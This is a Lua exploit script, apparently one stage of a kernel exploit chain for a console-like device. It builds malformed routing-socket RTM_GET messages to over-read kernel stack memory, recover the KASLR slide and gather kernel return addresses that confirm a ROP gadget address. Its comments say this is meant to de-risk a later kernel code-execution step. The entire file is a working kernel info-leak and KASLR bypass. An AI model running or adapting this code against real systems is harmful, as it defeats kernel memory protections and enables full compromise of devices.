-- F12 anchor-harvest v2: loop the RTM_GET over-read N times and ACCUMULATE every distinct 14.00 .text
-- pointer (RVA) seen in the ~0x100B leak window. The leak reflects rtsock's call chain plus stale
-- deeper-frame return addresses, which vary call-to-call -> looping harvests anchors across the text
-- range, including LOW-RVA syscall/trap-dispatch sites BELOW the F7 gadget RVA (0x4277a0) that a single
-- shot misses. Goal: anchors bracketing 0x4277a0, all coherent at the F12 slide, to de-risk the bt fire
-- (wrong gadget addr = kernel panic). NON-DESTRUCTIVE (pure info-leak, read-only).
-- Run: python3 send_lua.py 192.168.48.93 9026 f12_harvest.lua
syscall.resolve({ getpid = 20, getuid = 24, close = 6, socket = 97, setsockopt = 105, write = 4,
                  nanosleep = 240, recvfrom = 29, gettimeofday = 116, sched_yield = 331 })

local AF_ROUTE, SOCK_RAW, AF_INET, AF_INET6 = 17, 3, 2, 0x1c
local SOL_SOCKET, SO_USELOOPBACK = 0xffff, 0x40
local RTM_VERSION, RTM_GET = 5, 4
local RTA_DST, RTA_GENMASK, RTA_AUTHOR = 0x1, 0x8, 0x40
local RTM_HDR, MSG_DONTWAIT = 0x98, 0x80
local GUARD_LO = 0x83b5c310
local TEXTBASE_LO = 0x80210000
local TEXT_SPAN   = 0xd00000
local GADGET_RVA  = 0x4277a0
local ITERS       = 200

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function rb(p) return num(memory.read_byte(p)) end
local function rd(p) return num(memory.read_dword(p)) end

function main()
  print("[HARV] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION) .. " iters=" .. ITERS)

  local fd = num(syscall.socket(AF_ROUTE, SOCK_RAW, 0))
  if not (fd >= 0 and fd < 0x10000) then print("[HARV] socket FAILED err=" .. errstr()); return end
  local one = memory.alloc(4); memory.write_dword(one, 1)
  syscall.setsockopt(fd, SOL_SOCKET, SO_USELOOPBACK, one, 4)

  local dst_off, genmask_off = RTM_HDR, RTM_HDR + 0x10
  local author_off = genmask_off + 0x100
  local msglen = author_off + 0x100
  local msg = memory.alloc(msglen)
  local function build_msg()
    zero(msg, msglen)
    memory.write_word(msg + 0x00, msglen)
    memory.write_byte(msg + 0x02, RTM_VERSION)
    memory.write_byte(msg + 0x03, RTM_GET)
    memory.write_dword(msg + 0x0c, RTA_DST + RTA_GENMASK + RTA_AUTHOR)
    memory.write_dword(msg + 0x14, 0x13371337)
    memory.write_byte(msg + dst_off + 0x00, 0x10)
    memory.write_byte(msg + dst_off + 0x01, AF_INET)
    memory.write_dword(msg + dst_off + 0x04, 0x0100007f)
    memory.write_byte(msg + genmask_off + 0x00, 0xff)
    memory.write_byte(msg + author_off + 0x00, 0xff)
    memory.write_byte(msg + author_off + 0x01, AF_INET6)
  end

  local ts = memory.alloc(0x10); memory.write_qword(ts, 0); memory.write_qword(ts + 8, 2000000)
  local reply_cap = 0x800
  local reply = memory.alloc(reply_cap)
  local tv = memory.alloc(0x10)

  local slide = nil
  local base_lo, text_hi
  local text_rva = {}   -- rva(number) -> count
  local data_hits = 0
  local shots = 0

  for it = 1, ITERS do
    -- perturb the kernel stack with assorted syscalls of varied depth so stale slots below the
    -- rtsock buffer differ between shots (more distinct return-address anchors harvested)
    syscall.getpid(); syscall.getuid(); syscall.gettimeofday(tv, 0); syscall.sched_yield()
    build_msg()
    syscall.write(fd, msg, msglen)
    syscall.nanosleep(ts, 0); zero(reply, reply_cap)
    local got = num(syscall.recvfrom(fd, reply, reply_cap, MSG_DONTWAIT, 0, 0))
    if got > 0 then
      local author = -1
      for i = RTM_HDR, got - 2 do
        if rb(reply + i) == 0xff and rb(reply + i + 1) == AF_INET6 then author = i; break end
      end
      if author >= 0 then
        local r_lo = rd(reply + author + 0xa8)
        local r_hi = rd(reply + author + 0xac)
        local s = r_lo - GUARD_LO
        if r_hi == 0xffffffff and s > 0 and s % 0x10000 == 0 then
          if slide == nil then
            slide = s; base_lo = TEXTBASE_LO + slide; text_hi = base_lo + TEXT_SPAN
            print(string.format("[HARV] slide=0x%x base=0xffffffff%08x .text=[%08x,%08x) predictedGadget=0xffffffff%08x",
              slide, base_lo, base_lo, text_hi, base_lo + GADGET_RVA))
          end
          if s == slide then
            shots = shots + 1
            for off = 0, 0x100 - 8 do
              if rd(reply + author + off + 4) == 0xffffffff then
                local lo = rd(reply + author + off)
                if lo >= base_lo and lo < text_hi then
                  local rva = lo - base_lo
                  text_rva[rva] = (text_rva[rva] or 0) + 1
                end
              end
            end
          end
        end
      end
    end
  end
  syscall.close(fd)

  if slide == nil then print("[HARV] slide never recovered — abort"); return end

  -- sorted unique RVAs
  local list = {}
  for rva,_ in pairs(text_rva) do list[#list+1] = rva end
  table.sort(list)
  print(string.format("[HARV] shots=%d  distinct .text RVAs=%d  (GADGET_RVA=0x%x)", shots, #list, GADGET_RVA))
  local below, above = 0, 0
  for _, rva in ipairs(list) do
    local mark = ""
    if rva < GADGET_RVA then below = below + 1; mark = "  <gadget" else above = above + 1 end
    print(string.format("[HARV]  RVA=0x%07x  x%d  14.22VA=0x%08x%s", rva, text_rva[rva], TEXTBASE_LO + rva, mark))
  end
  print(string.format("[HARV] bracket: %d anchors BELOW gadget, %d ABOVE", below, above))
  print("[HARV] done — feed RVAs to 14.22 IDA: each should land on an instr boundary (return site) at shift 0")
end
main()
